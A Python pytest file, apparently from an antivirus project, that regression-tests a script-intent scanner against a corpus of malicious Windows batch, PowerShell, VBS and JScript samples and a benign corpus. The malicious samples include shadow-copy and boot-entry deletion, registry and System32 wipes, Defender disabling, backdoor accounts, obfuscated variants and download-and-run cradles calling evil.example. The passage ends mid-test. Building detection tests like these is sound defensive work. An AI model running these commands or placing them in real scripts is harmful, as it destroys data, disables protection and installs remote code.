"""自研脚本意图分析引擎回归：覆盖破坏性脚本、去混淆与低误报。"""

from __future__ import annotations

import base64
import gzip
from pathlib import Path

import pytest

from dreamav.scan import script_intent
from dreamav.scan.script_intent import (
    ScriptIntentScanner,
    analyze_bytes,
    analyze_file,
    analyze_text,
)

MALICIOUS_SCRIPTS = {
    "boot_entry_delete": "bcdedit /delete {current} /f\nbcdedit /delete {bootmgr} /f\nvssadmin delete shadows /all /quiet\n",
    "boot_recovery_disable": "bcdedit /set {default} recoveryenabled no\nbcdedit /set {default} bootstatuspolicy ignoreallfailures\nvssadmin delete shadows /all /quiet\n",
    "shadow_wmic": "wmic shadowcopy delete\nwbadmin delete catalog -quiet\n",
    "registry_system_delete": 'reg delete "HKLM\\SYSTEM" /f\nreg delete "HKLM\\SOFTWARE" /f\n',
    "registry_class_delete": "reg delete HKCR\\CLSID /f /va\nreg delete HKLM\\SYSTEM /f\n",
    "registry_hive_wipe": "reg delete HKU\\.DEFAULT /f\nreg delete HKLM\\SYSTEM /f\n",
    "system_dir_wipe": "del /f /s /q C:\\Windows\\System32\\*.*\nrd /s /q C:\\Users\\*\n",
    "format_system": "format C: /fs:NTFS /q /y\n",
    "diskpart_clean": "select disk 0\nclean\n",
    "av_kill_taskkill": "taskkill /f /im MsMpEng.exe\ntaskkill /f /im 360tray.exe\n",
    "av_service_disable": "sc config WinDefend start= disabled\nsc stop WinDefend\nnet stop WinDefend\n",
    "account_backdoor": "net user backdoor P@ssw0rd! /add\nnet localgroup administrators backdoor /add\n",
    "account_tamper": "net user Guest /active:yes\nnet user Administrator /active:no\n",
    "download_certutil_exec": "certutil -urlcache -split -f http://evil.example/a.exe C:\\Users\\Public\\a.exe & start C:\\Users\\Public\\a.exe\n",
    "powershell_download_cradle": "IEX (New-Object Net.WebClient).DownloadString('http://evil.example/a.ps1')\n",
    "powershell_remove_system": "Remove-Item -Recurse -Force C:\\Windows\\System32\nClear-Disk -Number 0 -RemoveData\n",
    "powershell_shadow_pipeline": "Get-CimInstance Win32_ShadowCopy | Remove-CimInstance\nRemove-Item -Recurse -Force C:\\Windows\\System32\n",
    "batch_caret_obfuscation": "v^s^s^a^d^m^i^n delete shadows /all /quiet\nb^c^d^e^d^i^t /delete {current} /f\nr^e^g delete HKLM\\SYSTEM /f\n",
    "batch_var_concat": "set a=vs& set b=sadmin& set c=de& set d=lete& %a%%b% %c%%d% shadows /all /quiet\n",
    "batch_substring": "set x=vssadmin delete shadows /all /quiet\n%x:~0,8% %x:~9,6% %x:~16,7% /all /quiet\n",
    "echo_dropper": "echo vssadmin delete shadows /all /quiet>>drop.bat\ncall drop.bat\n",
    "vbs_shell_run": 'Set sh = CreateObject("WScript.Shell")\r\nsh.Run "cmd /c vssadmin delete shadows /all /quiet", 0\r\n',
    "reg_policy_lock": 'reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System" /v DisableTaskMgr /t REG_DWORD /d 1 /f\nreg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System" /v DisableRegistryTools /t REG_DWORD /d 1 /f\n',
    "wmic_delete_shadow": "wmic shadowcopy delete\nreg delete HKLM\\SYSTEM /f\n",
    "dollar_env_delete": "Remove-Item -Recurse -Force $env:Windir\\System32\n",
    "start_opt_title": 'start /min "" cmd /c vssadmin delete shadows /all /quiet\n',
    "variable_amp": 'set "x=vssadmin delete shadows /all /quiet & bcdedit /delete {current} /f"\n%x%\n',
    "for_loop_wipe": 'for /d %%i in (C:\\Windows\\*) do rd /s /q "%%i"\n',
    "powershell_pipeline_wipe": "Get-ChildItem C:\\Windows\\System32 -Recurse | Remove-Item -Force\n",
    "powershell_block": 'powershell -Command "& { vssadmin delete shadows /all /quiet; bcdedit /delete {current} /f }"\n',
    "wmic_process_create": 'wmic process call create "cmd /c vssadmin delete shadows /all /quiet"\n',
    "full_path_cmd": 'C:\\Windows\\System32\\cmd.exe /c "reg delete HKLM\\SYSTEM /f"\n',
    "comspec_wrapper": '%comspec% /c vssadmin delete shadows /all /quiet\n',
    "ps_userprofile_wipe": "Remove-Item -Recurse -Force $env:USERPROFILE\n",
    "av_kill_fi_taskkill": 'taskkill /f /fi "imagename eq MsMpEng.exe"\n',
    "av_defender_service_stop": 'net stop "Windows Defender Antivirus Service"\n',
    "reg_defender_exclusions": 'reg add "HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Paths" /v C:\\temp /t REG_SZ /d C:\\temp /f\n',
    "netsh_firewall_off": "netsh advfirewall set allprofiles state off\n",
    "wmic_av_terminate": 'wmic process where "name=\'MsMpEng.exe\'" call terminate\n',
    "schtasks_security_delete": 'schtasks /delete /tn "Microsoft\\Windows\\Defender\\Scan" /f\n',
    "bitlocker_off": "manage-bde -off C:\n",
    "wevtutil_clear_security": "wevtutil cl Security\n",
    "cipher_wipe_free": "cipher /w:C:\\\n",
    "fsutil_delete_journal": "fsutil usn deletejournal /d C:\n",
    "taskkill_wildcard": "taskkill /f /im *\n",
    "ps_firewall_profile_off": "Set-NetFirewallProfile -Profile Domain,Public,Private -Enabled False\n",
    "ps_bitlocker_disable": 'Disable-BitLocker -MountPoint "C:"\n',
    "ps_clear_eventlog": "Clear-EventLog -LogName Security\n",
    "ps_herestring_iex": '$cmd = @"\nvssadmin delete shadows /all /quiet\n"@\nInvoke-Expression $cmd\n',
    "ps_string_concat_iex": "powershell -c \"$a='vssadmin'; $b=' delete shadows /all /quiet'; iex ($a+$b)\"\n",
    "ps_char_iex": "iex ([char]118+[char]115+[char]115+[char]97+[char]100+[char]109+[char]105+[char]110+' delete shadows /all /quiet')\n",
    "ps_b64_var_iex": "$b = 'dnNzYWRtaW4gZGVsZXRlIHNoYWRvd3MgL2FsbCAvcXVpZXQ='\niex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($b)))\n",
    "vbs_chr_run": 'Set sh = CreateObject("WScript.Shell")\r\nsh.Run Chr(99)&Chr(109)&Chr(100)&" /c vssadmin delete shadows /all /quiet", 0\r\n',
    "js_fromcharcode_run": 'var sh = new ActiveXObject("WScript.Shell");\r\nvar c = String.fromCharCode(118,115,115,97,100,109,105,110,32,100,101,108,101,116,101,32,115,104,97,100,111,119,115,32,47,97,108,108,32,47,113);\r\nsh.Run(c);\r\n',
    "vbs_fso_deletefolder": 'Set fso = CreateObject("Scripting.FileSystemObject")\r\nfso.DeleteFolder "C:\\Windows\\System32", True\r\n',
    "certutil_decode_exec_file": "certutil -decode payload.b64 payload.ps1 & powershell -ExecutionPolicy Bypass -File payload.ps1\n",
    "icacls_system_grant": "icacls C:\\Windows\\System32 /grant Everyone:F /T /C\n",
    "takeown_system32": "takeown /f C:\\Windows\\System32 /r /d y\n",
    "bat_del_bootmgr_direct": "del C:\\bootmgr\n",
    "bat_del_sam_direct": "del C:\\Windows\\System32\\config\\SAM\n",
    "bat_path_traversal_system32": "rd /s /q C:\\Windows\\System32\\..\\System32\n",
    "bat_diskshadow_delete_shadows": "delete shadows all\n",
    "bat_forfiles_system_delete": 'forfiles /p C:\\Windows\\System32 /s /c "cmd /c del @path"\n',
    "bat_powershell_positional_hidden": (
        'powershell -NoProfile -WindowStyle Hidden "vssadmin delete shadows /all /quiet"\n'
    ),
    "bat_mshta_user_path_download": (
        "certutil -urlcache -split -f http://evil.example/a.hta C:\\Users\\Public\\a.hta & "
        "mshta C:\\Users\\Public\\a.hta\n"
    ),
    "ps_io_directory_delete": (
        "[System.IO.Directory]::Delete('C:\\Windows\\System32', $true)\n"
    ),
    "ps_directoryinfo_delete": (
        "$d=[IO.DirectoryInfo]::new('C:\\Windows\\System32')\n$d.Delete($true)\n"
    ),
    "ps_base64_split_chain": (
        "$b=[Convert]::FromBase64String('dnNzYWRtaW4gZGVsZXRlIHNoYWRvd3MgL2FsbCAvcXVpZXQ=')\n"
        "$c=[Text.Encoding]::UTF8.GetString($b)\niex $c\n"
    ),
    "ps_format_operator_iex": (
        "$x = ('{0}{1}' -f 'vssadmin',' delete shadows /all /quiet'); iex $x\n"
    ),
    "ps_replace_operator_iex": (
        "$x = 'vssxadmin delete shadows /all /quiet' -replace 'x',''; iex $x\n"
    ),
    "ps_method_replace_iex": (
        "$x = 'vssxadmin delete shadows /all /quiet'.Replace('x',''); iex $x\n"
    ),
    "ps_set_itemproperty_defender": (
        "Set-ItemProperty -Path 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows Defender' "
        "-Name DisableAntiSpyware -Value 1\n"
    ),
    "ps_set_itemproperty_policy_lock": (
        "Set-ItemProperty -Path 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System' "
        "-Name DisableTaskMgr -Value 1\n"
        "Set-ItemProperty -Path 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System' "
        "-Name DisableRegistryTools -Value 1\n"
    ),
    "ps_remove_registry_provider": (
        "Remove-Item -Path 'HKLM:\\SYSTEM' -Recurse -Force\n"
    ),
    "ps_pipeline_stop_security_process": "Get-Process MsMpEng | Stop-Process -Force\n",
    "ps_webclient_variable_cradle": (
        "$wc = New-Object Net.WebClient\n"
        "$wc.DownloadString('http://evil.example/a.ps1') | iex\n"
    ),
    "vbs_shellexecute_cmd": (
        'Set sh = CreateObject("Shell.Application")\r\n'
        'sh.ShellExecute "cmd.exe", "/c vssadmin delete shadows /all /quiet", "", "open", 0\r\n'
    ),
    "vbs_inline_shellexecute": (
        'CreateObject("Shell.Application").ShellExecute "cmd.exe", '
        '"/c vssadmin delete shadows /all /quiet"\r\n'
    ),
    "vbs_getfolder_delete_true": (
        'Set fso = CreateObject("Scripting.FileSystemObject")\r\n'
        'fso.GetFolder("C:\\Windows\\System32").Delete True\r\n'
    ),
    "vbs_wmi_process_create": (
        'Set wmi = GetObject("winmgmts:\\\\.\\root\\cimv2:Win32_Process")\r\n'
        'wmi.Create "cmd /c vssadmin delete shadows /all /quiet"\r\n'
    ),
    "js_shellexecute_cmd": (
        'var sh = new ActiveXObject("Shell.Application");\r\n'
        'sh.ShellExecute("cmd.exe", "/c vssadmin delete shadows /all /quiet");\r\n'
    ),
}

BENIGN_SCRIPTS = {
    "echo_only": "echo bcdedit /delete {current} /f\necho vssadmin delete shadows /all /quiet\necho reg delete HKLM\\SYSTEM /f\n",
    "rem_only": "rem bcdedit /delete {current} /f\n:: vssadmin delete shadows /all /quiet\n",
    "queries": "@echo off\nbcdedit /enum\nvssadmin list shadows\nreg query HKLM\\SYSTEM\nsc query WinDefend\ntasklist | findstr /i MsMpEng\nnet user\nnet localgroup administrators\nipconfig /all\nexit /b 0\n",
    "bcdedit_help": "bcdedit /?\nbcdedit /enum {current}\n",
    "reg_export": "reg export HKLM\\SYSTEM backup.reg /y\n",
    "reg_delete_app": "reg delete HKCU\\Software\\MyApp /f\nreg delete \"HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Uninstall\\MyApp\" /f\n",
    "temp_cleanup": "del /q %TEMP%\\*.tmp\ndel /f /q C:\\Windows\\Temp\\*.log\nrd /s /q \"%TEMP%\\cache\"\nrd /s /q C:\\Build\\out\n",
    "ps_temp_cleanup": "Remove-Item -Recurse -Force $env:TEMP\\build\nRemove-Item -Recurse -Force C:\\Users\\dev\\project\\node_modules\n",
    "single_account_add": "net user backup /add\n",
    "single_account_disable": "net user Administrator /active:no\n",
    "single_account_enable": "net user Guest /active:yes\n",
    "app_service": "sc stop MyAppService\nsc config MyApp start= disabled\nsc query WinDefend\n",
    "normal_taskkill": "taskkill /f /im notepad.exe\ntaskkill /f /im MyApp.exe\ntaskkill /f /im explorer.exe\n",
    "normal_download": "certutil -hashfile setup.bin SHA256\nInvoke-WebRequest -Uri https://example.com/installer.msi -OutFile C:\\Temp\\installer.msi\nbitsadmin /transfer job http://example.com/file C:\\Temp\\file\nStart-BitsTransfer -Source https://example.com/a.zip -Destination C:\\Temp\\a.zip\n",
    "format_other_drive": "format D: /fs:exFAT /q /y\n",
    "diskpart_list": "diskpart\nexit\n",
    "reg_add_normal": "reg add HKCU\\Software\\MyApp /v Setting /d 1 /f\n",
    "ps_query": "Get-Service WinDefend\nGet-Process MsMpEng\nStop-Service -Name MyAppService\nRemove-LocalUser -Name olduser\n",
    "ps_write_host": "Write-Host \"bcdedit /delete {current} /f\"\n# vssadmin delete shadows /all /quiet\n",
    "vbs_notepad": 'Set sh = CreateObject("WScript.Shell")\r\nsh.Run "notepad.exe", 1\r\n',
    "batch_backup": "@echo off\nsetlocal\nset SRC=C:\\src\nset DST=D:\\backup\nrobocopy \"%SRC%\" \"%DST%\" /mir\necho backup done\npause\n",
    "grep_for_danger_words": "for /f \"delims=\" %%i in (list.txt) do echo %%i\nfindstr /i \"bcdedit vssadmin\" log.txt\n",
    "single_av_kill_context": "sc query WinDefend\n",
    "format_help": "format /?\n",
    "bcdedit_export": "bcdedit /export C:\\backup\\bcdbackup\n",
    "certutil_decode_benign": "certutil -decode input.b64 output.bin\n",
    "non_script_js": "const msg = 'bcdedit /delete {current} /f'; console.log(msg);\n",
    "for_loop_temp_clean": 'for /d %%i in (%TEMP%\\*) do rd /s /q "%%i"\n',
    "ps_pipeline_temp": "Get-ChildItem $env:TEMP\\cache -Recurse | Remove-Item -Force\n",
    "start_notepad": 'start "" /min notepad.exe\n',
    "wmic_list_shadow": "wmic shadowcopy list\n",
    "ps_block_benign": 'powershell -Command "& { Get-Service WinDefend }"\n',
    "start_user_txt": "start C:\\Users\\Public\\readme.txt\n",
    "ps_herestring_doc": '$help = @"\nUsage: vssadmin delete shadows /all /quiet bcdedit /delete {current}\n"@\nWrite-Host $help\n',
    "ps_herestring_write": 'Write-Output @"\nvssadmin delete shadows /all\n"@\n',
    "ps_assign_only": "$cmd = 'vssadmin delete shadows /all /quiet'\nWrite-Host $cmd\n",
    "ps_string_bare": "$note = 'bcdedit /delete {current} /f'; $note\n",
    "ps_download_only": "$u='https://example.com/app.zip'; Invoke-WebRequest $u -OutFile C:\\Temp\\app.zip\n",
    "ps_exclusion_query": "Get-MpPreference | Select-Object ExclusionPath\n",
    "ps_normal_schtasks": 'schtasks /create /tn "MyBackup" /tr "C:\\Scripts\\backup.cmd" /sc daily /st 02:00\n',
    "ps_normal_run_reg": 'reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v OneDrive /t REG_SZ /d "C:\\Program Files\\OneDrive\\OneDrive.exe" /f\n',
    "js_custom_run": "function run(x) { console.log(x); }\nrun('hello world');\n",
    "js_obj_run": "class Runner { run(cmd) { return cmd.length; } }\nconst r = new Runner(); r.run('vssadmin delete shadows');\n",
    "vbs_wmi_execquery": 'Set wmi = GetObject("winmgmts:")\nSet procs = wmi.ExecQuery("SELECT * FROM Win32_Process")\nFor Each p In procs\nWScript.Echo p.Name\nNext\n',
    "hta_plain_run": '<html><script language="javascript">\nfunction run(x) { return x + 1; }\nrun(1);\n</script></html>\n',
    "ps_b64_decode_print": "$s=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('aGVsbG8gd29ybGQ=')); Write-Host $s\n",
    "ps_herestring_url_doc": '$doc = @"\nDownload from https://example.com using Invoke-WebRequest\n"@\nWrite-Host $doc\n',
    "icacls_build_folder": "icacls C:\\Build\\out /grant Everyone:F /T /C\n",
    "icacls_program_files_app": "icacls \"C:\\Program Files\\MyApp\" /grant Everyone:F /T /C\n",
    "avplayer_kill_not_av": "taskkill /f /im avplayer.exe\n",
    "sensor_process_kill": "taskkill /f /im sensorapp.exe\n",
    "ps_sensor_stop": "Stop-Process -Name sensorapp -Force\n",
    "user_avg_project_cleanup": "rd /s /q C:\\Users\\avg\\project\\build\n",
    "ps_user_avg_cleanup": "Remove-Item -Recurse -Force C:\\Users\\avg\\project\\build\n",
    "ps_io_temp_delete": "[System.IO.Directory]::Delete($env:TEMP + '\\build', $true)\n",
    "ps_normal_registry_set": (
        "Set-ItemProperty -Path 'HKCU:\\Software\\MyApp' -Name Setting -Value 1\n"
    ),
    "ps_normal_process_pipeline": "Get-Process notepad | Stop-Process -Force\n",
    "ps_query_process_pipeline": "Get-Process MsMpEng | Select-Object Name\n",
    "ps_hidden_service_query": (
        'powershell -NoProfile -WindowStyle Hidden "Get-Service WinDefend"\n'
    ),
    "bat_forfiles_temp_clean": (
        'forfiles /p %TEMP%\\cache /s /c "cmd /c del @path"\n'
    ),
    "vbs_shellexecute_notepad": (
        'Set sh = CreateObject("Shell.Application")\r\n'
        'sh.ShellExecute "notepad.exe", "C:\\Temp\\a.txt", "", "open", 1\r\n'
    ),
    "vbs_delete_temp_folder": (
        'Set fso = CreateObject("Scripting.FileSystemObject")\r\n'
        'fso.DeleteFolder "C:\\Users\\dev\\AppData\\Local\\Temp\\cache", True\r\n'
    ),
}


def test_cmd_bat_infected_real_sample_is_detected() -> None:
    sample = Path(r"D:\CMD.bat.infected")
    if not sample.is_file():
        pytest.skip("用户样本不存在")
    res = analyze_file(sample)
    assert res.verdict == "malicious"
    assert res.score >= 0.74
    assert "KillWin" in res.families
    assert "Ransom" in res.families
    assert "intent_boot_entry_delete" in res.signals
    assert "intent_registry_hive_delete" in res.signals
    assert "intent_shadow_wipe" in res.signals


def test_cmd_bat_infected_content_without_extension_is_detected() -> None:
    payload = b"bcdedit /delete {current} /f\r\nreg delete \"HKLM\\SYSTEM\" /f\r\nvssadmin delete shadows /all /quiet\r\n"
    res = analyze_bytes(payload, filename="CMD.bat.infected")
    assert res.verdict == "malicious"
    res2 = analyze_bytes(payload, filename="renamed.tmp")
    assert res2.verdict == "malicious"


@pytest.mark.parametrize("name,script", sorted(MALICIOUS_SCRIPTS.items()))
def test_malicious_script_corpus_detected(name: str, script: str) -> None:
    suffix = (
        ".vbs" if name.startswith("vbs_")
        else (
            ".ps1" if name.startswith(("powershell_", "ps_"))
            else (
                ".js" if name.startswith("js_")
                else (".hta" if name.startswith("hta_") else ".bat")
            )
        )
    )
    res = analyze_text(script, filename=f"{name}{suffix}")
    assert res.verdict in ("suspicious", "malicious"), (name, res.to_dict())
    assert res.score >= 0.35


@pytest.mark.parametrize("name,script", sorted(BENIGN_SCRIPTS.items()))
def test_benign_script_corpus_has_no_false_positive(name: str, script: str) -> None:
    suffix = (
        ".vbs" if name.startswith("vbs_")
        else (
            ".ps1" if name.startswith(("ps_", "powershell_"))
            else (
                ".js" if name.startswith("js_")
                else (".hta" if name.startswith("hta_") else ".bat")
            )
        )
    )
    if name == "non_script_js":
        suffix = ".js"
    res = analyze_text(script, filename=f"{name}{suffix}")
    assert res.verdict == "clean", (name, res.to_dict())


def test_powershell_encoded_command_is_decoded_and_detected() -> None:
    payload = "vssadmin delete shadows /all /quiet; bcdedit /delete {current} /f"
    enc = base64.b64encode(payload.encode("utf-16-le")).decode()
    ps = f"powershell -NoProfile -ExecutionPolicy Bypass -EncodedCommand {enc}\n"
    res = analyze_text(ps, filename="run.ps1")
    assert res.verdict == "malicious"
    assert "intent_shadow_wipe" in res.signals
    assert "intent_boot_entry_delete" in res.signals
    assert any(f.decoded for f in res.findings)


def test_ps_frombase64string_iex_is_decoded() -> None:
    inner = "vssadmin delete shadows /all /quiet; reg delete HKLM\\SYSTEM /f; bcdedit /delete {current} /f"
    enc = base64.b64encode(inner.encode("utf-16-le")).decode()
    ps = f"$p = [Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('{enc}')); IEX $p\n"
    res = analyze_text(ps, filename="stage.ps1")
    assert res.verdict in ("suspicious", "malicious")
    assert "intent_shadow_wipe" in res.signals


def test_wrapper_recursion_and_obfuscation_support() -> None:
    res = analyze_text(
        'Set sh = CreateObject("WScript.Shell")\r\n'
        'sh.Run "cmd /c p^o^w^e^r^s^h^e^l^l -w hidden -enc '
        + base64.b64encode("vssadmin delete shadows /all /quiet".encode("utf-16-le")).decode()
        + '", 0\r\n'
    )
    assert res.verdict != "clean"
    assert any(f.id in ("intent_shadow_wipe", "intent_av_disarm") for f in res.findings)


def test_scan_directory_collects_findings(tmp_path: Path) -> None:
    good = tmp_path / "good.bat"
    good.write_text("@echo off\necho hello\n", encoding="utf-8")
    bad = tmp_path / "bad.cmd"
    bad.write_text("vssadmin delete shadows /all /quiet\n", encoding="utf-8")
    scanner = ScriptIntentScanner()
    hits = scanner.scan_directory(tmp_path)
    paths = {Path(p).name for p, _ in hits}
    assert paths == {"bad.cmd"}
    assert hits[0][1].verdict == "suspicious"


def test_binary_file_is_not_flagged(tmp_path: Path) -> None:
    p = tmp_path / "sample.exe"
    p.write_bytes(b"MZ\x90\x00" + b"\x00" * 100 + b"vssadmin delete shadows /all /quiet")
    res = script_intent.analyze_file(p)
    assert res.verdict == "clean"
    assert res.kind == "binary"


def test_gzip_compressed_encoded_command_is_decoded() -> None:
    payload = "vssadmin delete shadows /all /quiet; reg delete HKLM\\SYSTEM /f; bcdedit /delete {current} /f"
    blob = base64.b64encode(gzip.compress(payload.encode("utf-8"))).decode()
    ps = f"powershell -NoProfile -EncodedCommand {blob}\n"
    res = analyze_text(ps, filename="packed.ps1")
    assert res.verdict == "malicious"
    assert "intent_shadow_wipe" in res.signals
    assert any(f.decoded for f in res.findings)


def test_schtasks_encoded_payload_is_decoded_and_detected() -> None:
    payload = "vssadmin delete shadows /all /quiet"
    enc = base64.b64encode(payload.encode("utf-16-le")).decode()
    script = (
        'schtasks /create /tn "Updater" /tr "powershell -NoP -W Hidden -Enc '
        + enc
        + '" /sc minute /mo 5\n'
    )
    res = analyze_text(script, filename="task.bat")
    assert res.verdict in ("suspicious", "malicious")
    assert "intent_shadow_wipe" in res.signals
    assert "intent_persist_schtasks_payload" in res.signals


def test_full_path_powershell_hidden_encoded_download_is_detected() -> None:
    payload = "IEX (iwr http://evil.example/payload.ps1)"
    enc = base64.b64encode(payload.encode("utf-16-le")).decode()
    script = (
        "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe "
        f"-NoP -W Hidden -EncodedCommand {enc}\n"
    )
    res = analyze_text(script, filename="stage.bat")
    assert res.verdict in ("suspicious", "malicious")
    assert "intent_download_ps" in res.signals
    assert "intent_inline_exec" in res.signals
    assert any(f.decoded for f in res.findings)


def test_engine_integration_reports_motif_malicious_for_infected_sample() -> None:
    from dreamav.scan.engine import ScanEngine
    from dreamav.scan.verdict import Verdict

    engine = ScanEngine(
        use_tree=False, use_cnn=False, use_yara=False, use_hashes=False,
        use_packers=False, use_enzyme=False, use_vision=False,
    )
    payload = (
        b"bcdedit /delete {current} /f\r\n"
        b"reg delete \"HKLM\\SYSTEM\" /f\r\n"
        b"vssadmin delete shadows /all /quiet\r\n"
    )
    res = engine.scan_bytes(payload, label="CMD.bat.infected")
    assert res.verdict is Verdict.MALICIOUS
    assert res.detection.startswith("Motif:")
    assert res.script is not None
    assert res.script["intent"]["verdict"] == "malicious"
    assert "intent_boot_entry_delete" in res.script["signals"]
    assert any("脚本破坏行为分析" in reason for reason in res.reasons)


def test_engine_integration_keeps_benign_echo_script_clean() -> None:
    from dreamav.scan.engine import ScanEngine
    from dreamav.scan.verdict import Verdict

    engine = ScanEngine(
        use_tree=False, use_cnn=False, use_yara=False, use_hashes=False,
        use_packers=False, use_enzyme=False, use_vision=False,
    )
    payload = (
        b"@echo off\r\n"
        b"echo bcdedit /delete {current} /f\r\n"
        b"echo vssadmin delete shadows /all /quiet\r\n"
        b"reg query HKLM\\SYSTEM\r\n"
    )
    res = engine.scan_bytes(payload, label="example.bat")
    assert res.verdict is Verdict.CLEAN
    assert res.detection == ""


def test_powershell_encoded_command_colon_syntax_is_decoded() -> None:
    payload = "vssadmin delete shadows /all /quiet"
    enc = base64.b64encode(payload.encode("utf-16-le")).decode()
    res = analyze_text(f"powershell -EncodedCommand:{enc}\n", filename="run.bat")
    assert res.verdict in ("suspicious", "malicious")
    assert "intent_shadow_wipe" in res.signals
    assert any(f.decoded for f in res.findings)


def test_powershell_positional_command_is_analyzed() -> None:
    res = analyze_text(
        'powershell -NoProfile -WindowStyle Hidden "vssadmin delete shadows /all /quiet"\n',
        filename="run.bat",
    )
    assert res.verdict in ("suspicious", "malicious")
    assert "intent_shadow_wipe" in res.signals
    assert "intent_hidden_invocation" in res.signals


def test_powershell_positional_unquoted_command_with_flags() -> None:
    res = analyze_text(
        "powershell -NoP -W Hidden Remove-Item -Recurse -Force C:\\Windows\\System32\n",
        filename="run.bat",
    )
    assert res.verdict in ("suspicious", "malicious")
    assert "intent_system_wipe" in res.signals


def test_powershell_split_base64_chain_reconstructs_payload() -> None:
    res = analyze_text(
        "$b=[Convert]::FromBase64String('"
        + base64.b64encode("vssadmin delete shadows /all /quiet".encode("utf-16-le")).decode()
        + "')\n$c=[Text.Encoding]::UTF8.GetString($b)\niex $c\n",
        filename="stage.ps1",
    )
    assert res.verdict in ("suspicious", "malicious")
    assert "intent_shadow_wipe" in res.signals
    assert "intent_obfuscated_command" in res.signals
    assert res.score >= 0.5


def test_security_name_matchers_reject_common_process_and_folder_false_positives() -> None:
    assert script_intent._is_security_process("MsMpEng.exe") is True
    assert script_intent._is_security_process("avp.exe") is True
    assert script_intent._is_security_process("avplayer.exe") is False
    assert script_intent._is_security_process("sensorapp.exe") is False
    assert script_intent._is_security_service("WinDefend") is True
    assert script_intent._is_security_service("Sense") is True
    assert script_intent._is_security_service("sensor_service") is False
    assert script_intent._is_security_directory("C:\\ProgramData\\Huorong\\Sysdiag") is True
    assert script_intent._is_security_directory("C:\\Program Files\\360\\360Safe") is True
    assert script_intent._is_security_directory("C:\\Users\\avg\\project") is False
    assert script_intent._is_security_directory("D:\\dev\\eset\\source") is False


def test_critical_single_file_delete_is_detected_but_normal_file_is_clean() -> None:
    boot = analyze_text("del C:\\bootmgr\n", filename="boot.bat")
    assert boot.verdict == "suspicious"
    assert "intent_boot_file_delete" in boot.signals
    sam = analyze_text("del C:\\Windows\\System32\\config\\SAM\n", filename="sam.bat")
    assert sam.verdict == "suspicious"
    assert "intent_system_file_delete" in sam.signals
    normal = analyze_text("del C:\\Windows\\System32\\notepad.exe\n", filename="app.bat")
    assert normal.verdict == "clean"


def test_io_delete_and_registry_provider_deletes_are_detected() -> None:
    io_res = analyze_text(
        "[System.IO.Directory]::Delete('C:\\Windows\\System32', $true)\n",
        filename="wipe.ps1",
    )
    assert io_res.verdict == "suspicious"
    assert "intent_system_wipe" in io_res.signals
    reg_res = analyze_text(
        "Remove-Item -Path 'HKLM:\\SYSTEM' -Recurse -Force\n",
        filename="wipe.ps1",
    )
    assert reg_res.verdict == "suspicious"
    assert "intent_registry_hive_delete" in reg_res.signals


def test_host_shell_execute_and_wmi_create_are_dispatched() -> None:
    vbs_res = analyze_text(
        'Set sh = CreateObject("Shell.Application")\r\n'
        'sh.ShellExecute "cmd.exe", "/c vssadmin delete shadows /all /quiet", "", "open", 0\r\n',
        filename="run.vbs",
    )
    assert vbs_res.verdict in ("suspicious", "malicious")
    assert "intent_shadow_wipe" in vbs_res.signals
    assert "intent_wrapper_exec" in vbs_res.signals
    wmi_res = analyze_text(
        'Set wmi = GetObject("winmgmts:\\\\.\\root\\cimv2:Win32_Process")\r\n'
        'wmi.Create "cmd /c vssadmin delete shadows /all /quiet"\r\n',
        filename="run.vbs",
    )
    assert wmi_res.verdict in ("suspicious", "malicious")
    assert "intent_shadow_wipe" in wmi_res.signals
    assert "intent_wmi_exec" in wmi_res.signals


def test_batch_obfuscation_variants_and_forfiles_are_detected() -> None:
    dotdot = analyze_text(
        "rd /s /q C:\\Windows\\System32\\..\\System32\n", filename="wipe.bat"
    )
    assert dotdot.verdict == "suspicious"
    assert "intent_system_wipe" in dotdot.signals
    forfiles_res = analyze_text(
        'forfiles /p C:\\Windows\\System32 /s /c "cmd /c del @path"\n',
        filename="wipe.bat",
    )
    assert forfiles_res.verdict == "suspicious"
    assert "intent_system_wipe" in forfiles_res.signals
    diskshadow = analyze_text("delete shadows all\n", filename="shadow.txt")
    assert diskshadow.verdict == "suspicious"
    assert "intent_shadow_wipe" in diskshadow.signals


def test_set_itemproperty_registry_writes_are_mapped_to_policy_rules() -> None:
    defender = analyze_text(
        "Set-ItemProperty -Path 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows Defender' "
        "-Name DisableAntiSpyware -Value 1\n",
        filename="disable.ps1",
    )
    assert defender.verdict == "suspicious"
    assert "intent_av_defender_disable" in defender.signals
    lock = analyze_text(
        "Set-ItemProperty -Path 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System' "
        "-Name DisableTaskMgr -Value 1\n"
        "Set-ItemProperty -Path 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System' "
        "-Name DisableRegistryTools -Value 1\n",
        filename="lock.ps1",
    )
    assert lock.verdict == "suspicious"
    assert "intent_policy_lockdown" in lock.signals


def test_powershell_array_join_split_reverse_and_char_math_obfuscation() -> None:
    arr = ",".join("'" + ch + "'" for ch in "vssadmin delete shadows /all /quiet")
    array_res = analyze_text(
        f"$a=@({arr}); iex ($a -join '')", filename="arr.ps1"
    )
    assert array_res.verdict in ("suspicious", "malicious")
    assert "intent_shadow_wipe" in array_res.signals
    assert "intent_inline_exec" in array_res.signals

    split_res = analyze_text(
        "$a = 'vssadmin delete shadows /all /quiet' -split ' '; iex ($a -join ' ')",
        filename="split.ps1",
    )
    assert split_res.verdict in ("suspicious", "malicious")
    assert "intent_shadow_wipe" in split_res.signals

    rev = "vssadmin delete shadows /all /quiet"[::-1]
    rev_res = analyze_text(
        f"$a='{rev}'\n$b=$a.ToCharArray()\n[array]::Reverse($b)\niex (-join $b)\n",
        filename="reverse.ps1",
    )
    assert rev_res.verdict in ("suspicious", "malicious")
    assert "intent_shadow_wipe" in rev_res.signals

    char_res = analyze_text(
